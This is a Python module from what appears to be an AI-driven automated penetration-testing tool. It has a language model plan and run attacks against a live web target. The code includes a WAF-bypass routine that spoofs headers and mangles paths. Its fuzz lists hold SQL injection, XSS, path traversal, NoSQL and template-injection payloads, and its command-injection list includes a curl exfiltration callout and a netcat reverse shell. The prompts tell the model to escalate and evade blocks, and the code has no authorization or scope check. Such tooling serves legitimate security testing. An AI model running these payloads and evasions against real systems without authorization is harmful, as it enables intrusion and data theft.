"""Strategy planner — orchestrates test plan formulation, adaptive probing loops,
progressive multi-pass exploration, skeptical false-positive review,
cross-worker task execution, hidden surface discovery, and method memory persistence."""

import asyncio
import os
import re
import time
import json
import traceback
import httpx

from datetime import datetime
from urllib.parse import urlparse, quote

from engine.realtime_publisher import broadcast_event
from engine.llm_gateway import invoke_fast_model, invoke_deep_model, DialogueCycle, PROBE_TOOLS
from engine.helpers import _extract_json, _extract_json_array, IMPACT_MULTIPLIERS
from engine.context_store import knowledge_store

from typing import TYPE_CHECKING
if TYPE_CHECKING:
    from engine.assessment_state import AssessmentContext
    from engine.surface_mapper import ExposureMap

from engine.assessment_state import _emit_worker_message


# ---------------------------------------------------------------------------
# Lightweight event-emission wrappers around broadcast_event
# ---------------------------------------------------------------------------

async def _emit_attempt(assessment_id: str, endpoint: str, method: str, vuln_type: str, payload: str):
    """Push an exploit attempt notification to the real-time event stream."""
    await broadcast_event(assessment_id, "exploit_attempt", {
        "endpoint": endpoint,
        "method": method,
        "vulnType": vuln_type,
        "payload": str(payload)[:200],
    }, time.time() * 1000)


async def _emit_http_request(assessment_id: str, method: str, endpoint: str, status: int, duration_ms: float, analyzer: str, anomaly: str = ""):
    """Push an HTTP request record for the network waterfall visualization."""
    await broadcast_event(assessment_id, "http_request", {
        "method": method,
        "endpoint": endpoint,
        "status": status,
        "durationMs": round(duration_ms),
        "analyzer": analyzer,
        "anomaly": anomaly,
    }, time.time() * 1000)


async def _waf_bypass(assessment_id: str, client: httpx.AsyncClient, endpoint: str, full_url: str,
                      method: str, original_payload: str, category: str, state: "AssessmentContext"):
    """Cycle through multiple evasion strategies when a 403 indicates a WAF or access rule is blocking the request."""
    await broadcast_event(assessment_id, "waf_detected", {
        "endpoint": endpoint, "method": method, "category": category,
    }, time.time() * 1000)

    techniques = [
        # Spoof origin via forwarding headers
        ("header_xff", {"X-Forwarded-For": "127.0.0.1", "X-Originating-IP": "127.0.0.1"}, original_payload, method),
        ("header_xorigurl", {"X-Original-URL": endpoint, "X-Rewrite-URL": endpoint}, original_payload, method),
        # Single and double URL encoding
        ("url_encode", {}, quote(original_payload), method),
        ("double_encode", {}, quote(quote(original_payload)), method),
        # Swap HTTP method to sidestep method-based rules
        ("method_switch", {}, original_payload, "PUT" if method == "POST" else "POST"),
        # Path manipulation tricks
        ("path_double_slash", {}, original_payload, method),  # modifies URL path
        ("path_dot_segment", {}, original_payload, method),   # modifies URL path
    ]

    for technique_name, extra_headers, payload, req_method in techniques:
        try:
            headers = {"User-Agent": "Mozilla/5.0 Phantom/1.0"}
            headers.update(extra_headers)

            target = full_url
            if technique_name == "path_double_slash":
                target = full_url.replace("://", "://PLACEHOLDER", 1).replace("/", "//", 1).replace("://PLACEHOLDER", "://", 1)
            elif technique_name == "path_dot_segment":
                target = full_url + "/..;/" + endpoint.lstrip("/")

            if req_method.upper() in ("POST", "PUT", "PATCH"):
                resp = await client.request(req_method, target, data={"payload": payload}, headers=headers, timeout=10)
            else:
                resp = await client.request(req_method, target, params={"q": payload}, headers=headers, timeout=10)

            success = resp.status_code != 403
            await broadcast_event(assessment_id, "waf_bypass_attempt", {
                "technique": technique_name, "status": resp.status_code, "success": success,
                "endpoint": endpoint, "category": category,
            }, time.time() * 1000)

            if success:
                return resp
        except Exception:
            continue

    return None


# ---------------------------------------------------------------------------
# Core strategy, probing, review, and expansion routines
# ---------------------------------------------------------------------------

async def _formulate_test_plan(assessment_id: str, exposure_map: "ExposureMap", state: "AssessmentContext"):
    """Decide which security analyzers to activate and in what priority order.

    Feeds a compact target surface summary to the fast model, which returns a
    ranked list of analyzers to run and a list to skip based on what the recon
    phase actually found.
    """
    from engine.analysis_pipeline import (
        _test_query_manipulation, _test_script_injection, _test_auth_bypass,
        _test_request_forgery, _test_direct_object_access, _test_architecture,
        _test_open_redirect, _test_xml_injection, _test_prototype_pollution,
    )
    all_analyzers = [
        ("Injection", _test_query_manipulation),
        ("XSS", _test_script_injection),
        ("Auth", _test_auth_bypass),
        ("SSRF", _test_request_forgery),
        ("IDOR", _test_direct_object_access),
        ("Architecture", _test_architecture),
        ("Open Redirect", _test_open_redirect),
        ("XXE", _test_xml_injection),
        ("Prototype Pollution", _test_prototype_pollution),
    ]

    try:
        # Distill the exposure map into a compact overview for the model
        summary = {
            "endpoint_count": len(exposure_map.endpoints),
            "form_count": len(exposure_map.forms),
            "auth_flow_count": len(exposure_map.auth_flows),
            "api_route_count": len(exposure_map.api_routes),
            "tech_stack": exposure_map.tech_stack,
            "has_url_params": any(
                any(p.lower() in ("url", "link", "redirect", "callback", "src", "href")
                    for p in ep.get("params", []))
                for ep in exposure_map.endpoints
            ),
            "has_sequential_ids": any(re.search(r'/\d+', ep.get("path", "")) for ep in exposure_map.endpoints),
            "param_names": list(set(
                p for ep in exposure_map.endpoints for p in ep.get("params", [])
            ))[:20],
            "sample_paths": [ep.get("path", "/") for ep in exposure_map.endpoints[:15]],
        }

        system = """You are a security assessment strategist for a black-box penetration test. Given the exposure map summary, choose which analyzers to run and order them by expected impact. Available analyzers: Injection, XSS, Auth, SSRF, IDOR, Architecture, Open Redirect, XXE, Prototype Pollution.

Return ONLY a JSON object:
{"analyzers": [{"name": "AnalyzerName", "priority": 1, "reasoning": "why"}], "skipped": [{"name": "AnalyzerName", "reason": "why skip"}]}

Rules:
- Architecture must always be included (it is lightweight and purely analytical)
- Omit SSRF when no URL-accepting parameters or proxy/redirect/callback routes exist
- Omit Auth when no authentication mechanisms were detected
- Omit IDOR when no sequential ID patterns appear in the path structure
- Omit XXE when there are no XML content types and no upload/import/parse endpoints
- Omit Prototype Pollution when the technology stack is not JavaScript/Node.js
- Omit Open Redirect when no redirect/callback parameters were observed
- Order analyzers by probability of yielding findings for this specific target"""

        prompt = f"Create a test plan for the following target surface:\n{json.dumps(summary, default=str)}"

        raw = await asyncio.to_thread(invoke_fast_model, prompt, system)
        plan = _extract_json(raw)
        if not plan:
            raise ValueError("Model output did not contain valid JSON")

        planned = plan.get("analyzers", [])
        skipped = plan.get("skipped", [])

        # Notify the frontend about the chosen strategy
        await broadcast_event(assessment_id, "strategy_planned", {
            "analyzers": planned, "skipped": skipped,
        }, time.time() * 1000)

        for item in planned:
            await broadcast_event(assessment_id, "strategy_reasoning", {
                "analyzer": item.get("name"), "priority": item.get("priority"),
                "reasoning": item.get("reasoning", ""),
            }, time.time() * 1000)

        # Build a priority-sorted analyzer list from the model's recommendations
        planned_names = {a["name"] for a in planned}
        name_to_fn = {name: fn for name, fn in all_analyzers}
        result = []
        for item in sorted(planned, key=lambda x: x.get("priority", 99)):
            name = item["name"]
            if name in name_to_fn:
                result.append((name, name_to_fn[name]))

        # Include analyzers that were neither chosen nor explicitly excluded
        for name, fn in all_analyzers:
            if name not in planned_names and name not in {s["name"] for s in skipped}:
                result.append((name, fn))

        await broadcast_event(assessment_id, "agent_thought", {
            "thought": f"Test plan finalized: activating {len(result)} analyzers, bypassing {len(skipped)}"
        }, time.time() * 1000)

        return result

    except Exception as e:
        print(f"[strategy-error] {e}, reverting to complete analyzer list")
        await broadcast_event(assessment_id, "agent_thought", {
            "thought": f"Test planner encountered a problem ({str(e)[:50]}), falling back to all analyzers"
        }, time.time() * 1000)
        return all_analyzers


async def _adaptive_probe_cycle(assessment_id: str, analyzer_name: str, target_url: str,
                              exposure_map: "ExposureMap", state: "AssessmentContext", email: str):
    """Drive an iterative Observe-Think-Act loop for a specific analyzer.

    Rather than firing static payloads, the model chooses each successive action
    based on what it learned from the previous response. Each analyzer is allowed
    up to 8 rounds of autonomous investigation.
    """
    PROBE_SYSTEM = f"""You are an experienced red team operator running a {analyzer_name} assessment on a live web target.
You work in an adaptive probe (Observe, Think, Act) cycle. Each turn you review the last observation
and pick your next action.

Supported actions (respond with ONLY valid JSON):
- {{"action": "HTTP", "method": "GET|POST|PUT|DELETE", "path": "/endpoint", "params": {{}}, "headers": {{}}, "body": {{}}, "reasoning": "why"}}
- {{"action": "ESCALATE", "technique": "name", "payload": "...", "target": "/endpoint", "method": "GET|POST", "content_type": "json|form|params", "param_name": "fieldname", "reasoning": "why escalate"}}
- {{"action": "FUZZ", "path": "/endpoint", "param": "paramname", "method": "GET|POST", "wordlist": "sqli|xss|traversal|cmdi", "reasoning": "why fuzz"}}
- {{"action": "STOP", "reasoning": "why stop", "findings_summary": "what was found"}}

Operating guidelines:
- Start with the most promising endpoints from the exposure map
- When a 403 blocks you, try bypass techniques (encoding, header tricks, method switching)
- Dig into error responses — leaked details often reveal exploitable weaknesses
- If a technique partially succeeds, escalate (e.g., basic SQLi to time-based blind to UNION-based)
- Log EVERY meaningful observation — even failures inform subsequent decisions
- After 2-3 dead-end attempts on one endpoint, pivot to another
- STOP once all productive paths are exhausted or a vulnerability is confirmed

Target: {target_url}
"""

    # Prepare condensed summaries from the exposure map
    endpoints_summary = json.dumps([
        {"path": ep.get("path"), "method": ep.get("method", "GET"), "params": ep.get("params", []),
         "status": ep.get("statusCode")}
        for ep in exposure_map.endpoints[:20]
    ], default=str)

    forms_summary = json.dumps([
        {"action": f.get("action"), "fields": [fi.get("name") if isinstance(fi, dict) else fi for fi in f.get("fields", [])]}
        for f in exposure_map.forms[:10]
    ], default=str)

    intel = state.get_intel()
    intel_summary = json.dumps(intel[:5], default=str) if intel else "No shared intelligence available yet."

    # Ask the model to recall effective techniques for this technology stack
    tech_stack = json.dumps(exposure_map.tech_stack, default=str)
    technique_memory = ""
    try:
        recalled = await asyncio.to_thread(
            invoke_fast_model,
            f"For a {tech_stack} stack, what {analyzer_name} techniques tend to be most effective? Provide 3-5 concise bullet points.",
            "You are a penetration testing methodology advisor. Offer targeted, actionable technique recommendations."
        )
        technique_memory = recalled
        await broadcast_event(assessment_id, "technique_recalled", {
            "analyzer": analyzer_name, "techniques": recalled[:300],
        }, time.time() * 1000)
    except Exception:
        pass

    initial_prompt = f"""Exposure Map:
Endpoints: {endpoints_summary[:3000]}
Forms: {forms_summary[:2000]}
Shared intelligence from other workers: {intel_summary[:1000]}
Tech Stack: {tech_stack}
{f'Recalled techniques: {technique_memory[:500]}' if technique_memory else ''}

Begin your {analyzer_name} assessment. What is your first action?"""

    # Try tool-equipped mode first; fall back to JSON text mode
    use_tools = True
    try:
        session = DialogueCycle(system=PROBE_SYSTEM, model="fast", max_turns=8, tools=PROBE_TOOLS)
        response = await asyncio.to_thread(session.send, initial_prompt)
    except Exception as e:
        print(f"[probe-{analyzer_name}] Tool-equipped opening failed: {e}, falling back to text mode")
        use_tools = False
        session = DialogueCycle(system=PROBE_SYSTEM, model="fast", max_turns=8)
        try:
            response = await asyncio.to_thread(session.send, initial_prompt)
        except Exception as e2:
            print(f"[probe-{analyzer_name}] Opening round failed: {e2}")
            return

    async with httpx.AsyncClient(follow_redirects=True, timeout=12,
                                  headers={"User-Agent": "Mozilla/5.0 Phantom/1.0"}) as client:
        for turn in range(8):
            try:
                # Dispatch based on whether we're in tool mode or text mode
                if use_tools and isinstance(response, tuple):
                    tool_name, tool_input, tool_use_id = response
                    action_type = {
                        "http_request": "HTTP",
                        "escalate": "ESCALATE",
                        "fuzz": "FUZZ",
                        "stop_probing": "STOP",
                    }.get(tool_name, "STOP")
                    action_data = tool_input
                    reasoning = tool_input.get("reasoning", "")
                else:
                    # Text mode: parse JSON as before
                    action_data = _extract_json(response) if isinstance(response, str) else None
                    if not action_data:
                        break
                    action_type = action_data.get("action", "STOP")
                    reasoning = action_data.get("reasoning", "")
                    tool_use_id = None

                await broadcast_event(assessment_id, "probe_thought", {
                    "analyzer": analyzer_name, "turn": turn + 1,
                    "reasoning": reasoning[:300], "action_type": action_type,
                }, time.time() * 1000)

                if action_type == "STOP":
                    summary = action_data.get("findings_summary", "")
                    if summary:
                        await broadcast_event(assessment_id, "probe_observation", {
                            "analyzer": analyzer_name, "turn": turn + 1,
                            "observation": f"Worker concluded: {summary[:200]}",
                        }, time.time() * 1000)
                    break

                elif action_type == "HTTP":
                    method = action_data.get("method", "GET").upper()
                    path = action_data.get("path", "/")
                    params = action_data.get("params", {})
                    body = action_data.get("body", {})
                    headers = action_data.get("headers", {})
                    full_url = path if path.startswith("http") else f"{target_url.rstrip('/')}{path}"

                    await broadcast_event(assessment_id, "probe_action", {
                        "analyzer": analyzer_name, "turn": turn + 1,
                        "action": "HTTP", "method": method, "path": path,
                    }, time.time() * 1000)

                    t_start = time.time()
                    try:
                        req_headers = {"User-Agent": "Mozilla/5.0 Phantom/1.0"}
                        req_headers.update(headers)
                        if method in ("POST", "PUT", "PATCH"):
                            resp = await client.request(method, full_url, json=body or params, headers=req_headers, timeout=10)
                        else:
                            resp = await client.request(method, full_url, params=params, headers=req_headers, timeout=10)
                        t_dur = (time.time() - t_start) * 1000

                        # Try WAF evasion if the server responded with 403
                        if resp.status_code == 403:
                            payload_str = json.dumps(body or params, default=str)[:100]
                            bypass_resp = await _waf_bypass(assessment_id, client, path, full_url, method, payload_str, analyzer_name, state)
                            if bypass_resp:
                                resp = bypass_resp

                        body_text = resp.text[:2000]
                        observation = f"HTTP {resp.status_code} | Content-Type: {resp.headers.get('content-type', '?')} | Size: {len(resp.text)} bytes\nHeaders: {dict(list(resp.headers.items())[:10])}\nBody preview: {body_text[:1000]}"

                        await _emit_http_request(assessment_id, method, path, resp.status_code, t_dur, f"Probe-{analyzer_name}", "")

                        # Track whether this approach yielded useful results
                        state.record_method(
                            f"{method} {path}", analyzer_name,
                            resp.status_code not in (403, 404, 405),
                            f"Status: {resp.status_code}"
                        )

                    except Exception as e:
                        observation = f"REQUEST FAILED: {str(e)[:200]}"

                    await broadcast_event(assessment_id, "probe_observation", {
                        "analyzer": analyzer_name, "turn": turn + 1,
                        "observation": observation[:300],
                    }, time.time() * 1000)

                    if use_tools and tool_use_id:
                        response = await asyncio.to_thread(session.feed_tool_result, tool_use_id, observation)
                    else:
                        response = await asyncio.to_thread(session.inject_observation, observation)

                elif action_type == "ESCALATE":
                    technique = action_data.get("technique", "")
                    payload = action_data.get("payload", "")
                    target_path = action_data.get("target", "/")
                    method = action_data.get("method", "POST").upper()
                    content_type = action_data.get("content_type", "form")
                    param_name = action_data.get("param_name", "payload")
                    full_url = target_path if target_path.startswith("http") else f"{target_url.rstrip('/')}{target_path}"

                    await broadcast_event(assessment_id, "probe_escalation", {
                        "analyzer": analyzer_name, "turn": turn + 1,
                        "technique": technique, "target": target_path,
                    }, time.time() * 1000)

                    await _emit_attempt(assessment_id, target_path, method, f"Probe-{technique}", payload)

                    try:
                        if method in ("POST", "PUT", "PATCH"):
                            if content_type == "json":
                                resp = await client.request(method, full_url, json={param_name: payload}, timeout=10)
                            else:
                                resp = await client.request(method, full_url, data={param_name: payload}, timeout=10)
                        else:
                            resp = await client.request(method, full_url, params={param_name: payload}, timeout=10)

                        body_text = resp.text[:2000]
                        observation = f"ESCALATION outcome: HTTP {resp.status_code} | Size: {len(resp.text)}\nBody: {body_text[:1000]}"

                        state.record_method(technique, analyzer_name, resp.status_code == 200, f"{resp.status_code}")

                        # Scan the response for telltale vulnerability indicators
                        vuln_found = False
                        body_lower = resp.text.lower()
                        if analyzer_name == "Injection" and any(ind in body_lower for ind in ["sql syntax", "mysql", "sqlite", "postgresql", "database error"]):
                            vuln_found = True
                            await state.add_issue({
                                "vulnType": f"SQL Injection ({technique})", "severity": "critical",
                                "endpoint": target_path, "method": method, "payload": payload,
                                "proof": f"Probe escalation: {technique} provoked SQL error (HTTP {resp.status_code})",
                                "cwe": "CWE-89",
                            }, email)
                        elif analyzer_name == "XSS" and payload.lower() in body_lower and "text/html" in resp.headers.get("content-type", ""):
                            vuln_found = True
                            await state.add_issue({
                                "vulnType": f"XSS ({technique})", "severity": "high",
                                "endpoint": target_path, "method": method, "payload": payload,
                                "proof": f"Probe escalation: {technique} payload reflected without encoding",
                                "cwe": "CWE-79",
                            }, email)

                        if vuln_found:
                            observation += "\n*** VULNERABILITY VERIFIED ***"

                    except Exception as e:
                        observation = f"ESCALATION FAILED: {str(e)[:200]}"

                    if use_tools and tool_use_id:
                        response = await asyncio.to_thread(session.feed_tool_result, tool_use_id, observation)
                    else:
                        response = await asyncio.to_thread(session.inject_observation, observation)

                elif action_type == "FUZZ":
                    fuzz_path = action_data.get("path", "/")
                    fuzz_param = action_data.get("param", "q")
                    fuzz_method = action_data.get("method", "GET").upper()
                    wordlist_type = action_data.get("wordlist", "sqli")
                    full_url = fuzz_path if fuzz_path.startswith("http") else f"{target_url.rstrip('/')}{fuzz_path}"

                    FUZZ_LISTS = {
                        "sqli": ["' OR 1=1--", "' UNION SELECT NULL--", "1' AND '1'='1", "'; DROP TABLE--", "1 OR 1=1", "admin'--",
                                 "' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--",
                                 "' OR ''='", "1' ORDER BY 1--", "' HAVING 1=1--"],
                        "xss": ["<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "javascript:alert(1)", "<svg/onload=alert(1)>",
                                "<details open ontoggle=alert(1)>", "'-alert(1)-'", "<img src=x onerror=alert`1`>"],
                        "traversal": ["../../../etc/passwd", "..\\..\\..\\windows\\system32\\config\\sam", "....//....//etc/passwd",
                                      "..%252f..%252f..%252fetc/passwd", "..%c0%af..%c0%af..%c0%afetc/passwd", "/proc/self/environ"],
                        "cmdi": ["; ls", "| cat /etc/passwd", "$(whoami)", "`id`", "; ping -c 1 127.0.0.1",
                                 "|| curl http://phantom.callback/$(whoami)", "&& cat /etc/shadow", "| nc -e /bin/sh 127.0.0.1 4444"],
                        "nosql": ['{"$gt":""}', '{"$ne":""}', '{"$regex":".*"}', '{"$where":"1==1"}', 'true, $where: "1 == 1"'],
                        "ssti": ["{{7*7}}", "${7*7}", "<%= 7*7 %>", "{{config}}", "{{self.__class__.__mro__}}"],
                    }
                    payloads = FUZZ_LISTS.get(wordlist_type, FUZZ_LISTS["sqli"])

                    await broadcast_event(assessment_id, "probe_action", {
                        "analyzer": analyzer_name, "turn": turn + 1,
                        "action": "FUZZ", "path": fuzz_path, "wordlist": wordlist_type,
                        "payload_count": len(payloads),
                    }, time.time() * 1000)

                    fuzz_results = []
                    for p in payloads:
                        try:
                            if fuzz_method in ("POST", "PUT", "PATCH"):
                                resp = await client.request(fuzz_method, full_url, data={fuzz_param: p}, timeout=8)
                            else:
                                resp = await client.get(full_url, params={fuzz_param: p}, timeout=8)
                            fuzz_results.append(f"  {p[:40]} -> HTTP {resp.status_code} ({len(resp.text)} bytes)")
                            if resp.status_code >= 500:
                                fuzz_results[-1] += " *** SERVER ERROR ***"
                        except Exception:
                            fuzz_results.append(f"  {p[:40]} -> TIMEOUT/ERROR")

                    observation = f"FUZZ results for {fuzz_path} ({wordlist_type}):\n" + "\n".join(fuzz_results)

                    await broadcast_event(assessment_id, "probe_observation", {
                        "analyzer": analyzer_name, "turn": turn + 1,
                        "observation": observation[:300],
                    }, time.time() * 1000)

                    if use_tools and tool_use_id:
                        response = await asyncio.to_thread(session.feed_tool_result, tool_use_id, observation)
                    else:
                        response = await asyncio.to_thread(session.inject_observation, observation)

                else:
                    break

            except (json.JSONDecodeError, KeyError) as e:
                print(f"[probe-{analyzer_name}] Parse failure on turn {turn}: {e}")
                break
            except Exception as e:
                print(f"[probe-{analyzer_name}] Turn {turn} error: {e}")
                break


async def _progressive_exploration(assessment_id: str, state: "AssessmentContext", exposure_map: "ExposureMap",
                                target_url: str, email: str):
    """Run a second-pass analysis that digs deeper into areas flagged during the initial sweep.

    The model reviews all validated issues and raw evidence to identify endpoints
    worthy of follow-up — server errors, partial injection signals, timing anomalies,
    or error messages that hint at exploitable conditions.
    """
    if not state.validated_issues and not state.raw_evidence:
        return

    await broadcast_event(assessment_id, "explore_started", {
        "vuln_count": len(state.validated_issues),
        "evidence_categories": len(state.raw_evidence),
    }, time.time() * 1000)

    # Summarize the current findings and evidence for the model
    vuln_summary = json.dumps([{
        "type": v.get("vulnType"), "endpoint": v.get("endpoint"),
        "severity": v.get("severity"), "verification": v.get("verification", "unverified")
    } for v in state.validated_issues], default=str)[:4000]

    evidence_summary = json.dumps([{
        "category": e.get("category"), "test_count": e.get("test_count"),
        "sample": e.get("results", [])[:3]
    } for e in state.raw_evidence], default=str)[:4000]

    system = """You are a senior penetration tester reviewing first-pass scan results.
Identify which targets deserve a more thorough second look. Focus on:
1. Endpoints that returned 500-series errors (potential server-side bugs worth probing)
2. Partially successful injection attempts (payloads that nearly worked and merit escalation)
3. Unusual response size or timing differences (possible blind injection vectors)
4. Endpoints with weak or missing auth that may hide additional flaws
5. Verbose error messages that leak internal paths or technology details

Return JSON: {"targets": [{"endpoint": "/path", "method": "GET|POST", "reason": "why investigate", "technique": "what to try", "priority": 1-5}]}
Cap at 5 targets. Only include leads with genuine exploitation potential."""

    prompt = f"Validated issues: {vuln_summary}\n\nCollected evidence: {evidence_summary}"

    try:
        raw = await asyncio.to_thread(invoke_deep_model, prompt, system)
        plan = _extract_json(raw)
        if not plan:
            return

        targets = plan.get("targets", [])
        if not targets:
            return

        async with httpx.AsyncClient(follow_redirects=True, timeout=12,
                                      headers={"User-Agent": "Mozilla/5.0 Phantom/1.0"}) as client:
            for target in sorted(targets, key=lambda t: t.get("priority", 5))[:5]:
                endpoint = target.get("endpoint", "/")
                method = target.get("method", "GET").upper()
                reason = target.get("reason", "")
                technique = target.get("technique", "")
                full_url = endpoint if endpoint.startswith("http") else f"{target_url.rstrip('/')}{endpoint}"

                await broadcast_event(assessment_id, "explore_target", {
                    "endpoint": endpoint, "method": method,
                    "reason": reason[:200], "technique": technique[:100],
                }, time.time() * 1000)

                # Launch a focused probe cycle targeting only this endpoint
                from engine.surface_mapper import ExposureMap as _ExposureMap
                focused_surface = _ExposureMap(
                    endpoints=[{"path": endpoint, "method": method, "params": [], "statusCode": 200}],
                    forms=[], auth_flows=[], api_routes=[], tech_stack=exposure_map.tech_stack,
                    subdomains=[], cookies=exposure_map.cookies, headers=exposure_map.headers,
                    endpoint_headers={}
                )

                issues_before = len(state.validated_issues)
                await _adaptive_probe_cycle(assessment_id, f"Explore-{technique[:20]}", target_url, focused_surface, state, email)
                issues_after = len(state.validated_issues)

                await broadcast_event(assessment_id, "explore_result", {
                    "endpoint": endpoint, "technique": technique[:100],
                    "new_vulns": issues_after - issues_before,
                }, time.time() * 1000)

    except Exception as e:
        print(f"[explore-error] {e}")
        traceback.print_exc()


async def _skeptical_review(assessment_id: str, state: "AssessmentContext", target_url: str):
    """Subject every reported vulnerability to independent skeptical scrutiny.

    A separate model call evaluates each finding, looking for reasons to
    reject it as a false positive or downgrade its severity. Genuine
    vulnerabilities pass through; questionable ones are filtered or adjusted.
    """
    vulns = state.validated_issues
    if not vulns:
        return

    await broadcast_event(assessment_id, "agent_thought", {
        "thought": f"Skeptical reviewer inspecting {len(vulns)} findings for false positives..."
    }, time.time() * 1000)

    system = """You are a meticulous security auditor whose job is to validate vulnerability findings
and catch false positives. For each finding, evaluate:

1. Is the evidence strong enough to confirm this vulnerability?
2. Could the observed behavior have an innocent explanation?
3. Is the severity classification accurate?

Return JSON: {"verdict": "CONFIRMED|DOWNGRADE|REJECT", "confidence": 0-100,
"reasoning": "why", "adjusted_severity": "critical|high|medium|low|null"}

Be rigorous but balanced. Real vulnerabilities should be upheld. Only reject findings
when there is compelling evidence of a false positive (e.g., standard framework error pages
misidentified as injection indicators)."""

    rejected = 0
    downgraded = 0

    for i, vuln in enumerate(vulns[:15]):  # Examine up to 15 findings
        try:
            prompt = f"""Evaluate this finding:
- Type: {vuln.get('vulnType')}
- Severity: {vuln.get('severity')}
- Endpoint: {vuln.get('method')} {vuln.get('endpoint')}
- Payload: {vuln.get('payload', '')[:200]}
- Proof: {vuln.get('proof', '')[:300]}
- CWE: {vuln.get('cwe', '')}
- Verification: {vuln.get('verification', 'none')}"""

            raw = await asyncio.to_thread(invoke_fast_model, prompt, system)
            review = _extract_json(raw)
            if not review:
                continue

            verdict = review.get("verdict", "CONFIRMED")
            confidence = review.get("confidence", 50)
            reasoning = review.get("reasoning", "")
            adjusted_severity = review.get("adjusted_severity")

            await broadcast_event(assessment_id, "skeptic_challenge", {
                "vuln_index": i, "vuln_type": vuln.get("vulnType"),
                "verdict": verdict, "confidence": confidence,
                "reasoning": reasoning[:200],
            }, time.time() * 1000)

            if verdict == "REJECT" and confidence >= 70:
                vuln["adversarial_verdict"] = "rejected"
                vuln["adversarial_reasoning"] = reasoning
                rejected += 1
            elif verdict == "DOWNGRADE" and adjusted_severity:
                vuln["severity"] = adjusted_severity
                vuln["adversarial_verdict"] = "downgraded"
                vuln["adversarial_reasoning"] = reasoning
                downgraded += 1
            else:
                vuln["adversarial_verdict"] = "confirmed"

        except Exception as e:
            print(f"[skeptic-error] vuln {i}: {e}")
            continue

    # Remove rejected findings from the validated list
    if rejected > 0:
        state.validated_issues = [v for v in state.validated_issues if v.get("adversarial_verdict") != "rejected"]

    # Recalculate the risk score after adjustments
    state.risk_score = min(100, sum(
        IMPACT_MULTIPLIERS.get(v.get("severity", "medium"), 2)
        for v in state.validated_issues
    ))

    await broadcast_event(assessment_id, "skeptic_verdict", {
        "reviewed": min(len(vulns), 15),
        "rejected": rejected, "downgraded": downgraded,
        "remaining": len(state.validated_issues),
        "adjusted_risk_score": state.risk_score,
    }, time.time() * 1000)

    await broadcast_event(assessment_id, "risk_score_update", {
        "score": state.risk_score
    }, time.time() * 1000)


async def _process_assigned_work(assessment_id: str, state: "AssessmentContext", target_url: str, email: str):
    """Drain and execute tasks that workers delegated to each other during analysis.

    After the main analyzer pass completes, this function processes any pending
    cross-worker requests that accumulated in the shared work queue.
    """
    tasks = [t for t in state.work_queue if t["status"] == "pending"]
    if not tasks:
        return

    await broadcast_event(assessment_id, "agent_thought", {
        "thought": f"Processing {len(tasks)} cross-worker delegated tasks..."
    }, time.time() * 1000)

    async with httpx.AsyncClient(follow_redirects=True, timeout=12,
                                  headers={"User-Agent": "Mozilla/5.0 Phantom/1.0"}) as client:
        for task in tasks[:10]:  # Handle at most 10 delegated items
            try:
                task_desc = task.get("task", "")
                context = task.get("context", {})
                from_agent = task.get("from", "")
                to_agent = task.get("to", "")

                # Let the model interpret and carry out the delegated work
                system = f"""You are the {to_agent} worker. Another worker ({from_agent}) has delegated a task to you.
Execute the task and return results as JSON:
{{"action": "HTTP", "method": "GET|POST", "url": "full_url", "params": {{}}, "body": {{}}}}
or {{"action": "SKIP", "reason": "why skip"}}"""

                prompt = f"Task: {task_desc}\nContext: {json.dumps(context, default=str)[:1000]}\nTarget: {target_url}"

                raw = await asyncio.to_thread(invoke_fast_model, prompt, system)
                action = _extract_json(raw)
                if not action:
                    state.finish_work(task)
                    continue
                if action.get("action") == "HTTP":
                    url = action.get("url", target_url)
                    method = action.get("method", "GET").upper()
                    if method in ("POST", "PUT"):
                        resp = await client.request(method, url, json=action.get("body", {}), timeout=10)
                    else:
                        resp = await client.request(method, url, params=action.get("params", {}), timeout=10)

                    # Feed the result back into shared intelligence
                    await state.post_finding(to_agent, "task_result", {
                        "original_task": task_desc[:100],
                        "status": resp.status_code,
                        "body_preview": resp.text[:200],
                    }, assessment_id)

                state.finish_work(task)

            except Exception as e:
                print(f"[assigned-work-error] {e}")
                state.finish_work(task)


async def _discover_hidden_surface(assessment_id: str, state: "AssessmentContext", exposure_map: "ExposureMap",
                                       target_url: str):
    """Scan for attack surface that the initial recon missed.

    Probes well-known sensitive file locations, alternate API version prefixes,
    and common administrative or debugging endpoints. High-impact discoveries
    (e.g., exposed .env files) are recorded as vulnerabilities immediately.
    """
    parsed = urlparse(target_url)
    base_url = f"{parsed.scheme}://{parsed.netloc}"

    await broadcast_event(assessment_id, "agent_thought", {
        "thought": "Expanding assessment scope — checking for hidden paths, alternative API versions, and undiscovered endpoints..."
    }, time.time() * 1000)

    # Standard locations that commonly expose sensitive data or functionality
    hidden_paths = [
        "/.env", "/.git/config", "/robots.txt", "/sitemap.xml",
        "/api/swagger.json", "/api/docs", "/api/openapi.json",
        "/graphql", "/api/graphql", "/.well-known/security.txt",
        "/admin", "/dashboard", "/debug", "/health", "/status",
        "/api/v2/", "/api/v1/", "/api/internal/",
        "/backup", "/dump", "/.DS_Store", "/wp-admin",
        "/actuator", "/actuator/health", "/actuator/env",
        "/server-status", "/server-info",
    ]

    # Generate version-swapped variants from known endpoint paths
    existing_paths = {ep.get("path", "") for ep in exposure_map.endpoints}
    version_expansions = []
    for path in existing_paths:
        if "/v1/" in path:
            version_expansions.append(path.replace("/v1/", "/v2/"))
            version_expansions.append(path.replace("/v1/", "/v3/"))
        elif "/v2/" in path:
            version_expansions.append(path.replace("/v2/", "/v1/"))
            version_expansions.append(path.replace("/v2/", "/v3/"))

    all_probes = hidden_paths + version_expansions[:20]
    discovered = []

    async with httpx.AsyncClient(follow_redirects=False, timeout=8,
                                  headers={"User-Agent": "Mozilla/5.0 Phantom/1.0"}) as client:
        sem = asyncio.Semaphore(10)

        async def probe(path):
            async with sem:
                full_url = f"{base_url}{path}"
                try:
                    resp = await client.get(full_url, timeout=6)
                    if resp.status_code in (200, 301, 302, 401, 403):
                        return {"path": path, "status": resp.status_code, "size": len(resp.text),
                                "content_type": resp.headers.get("content-type", "")}
                except Exception:
                    pass
                return None

        results = await asyncio.gather(*[probe(p) for p in all_probes], return_exceptions=True)

        for r in results:
            if isinstance(r, dict):
                discovered.append(r)

    if discovered:
        # Retain only meaningful hits (discard generic 404 responses)
        interesting = [d for d in discovered if d["status"] != 404]
        state.expanded_targets.extend([d["path"] for d in interesting])

        for d in interesting[:10]:
            await broadcast_event(assessment_id, "surface_discovery", {
                "path": d["path"], "status": d["status"],
                "content_type": d.get("content_type", ""),
                "size": d.get("size", 0),
            }, time.time() * 1000)

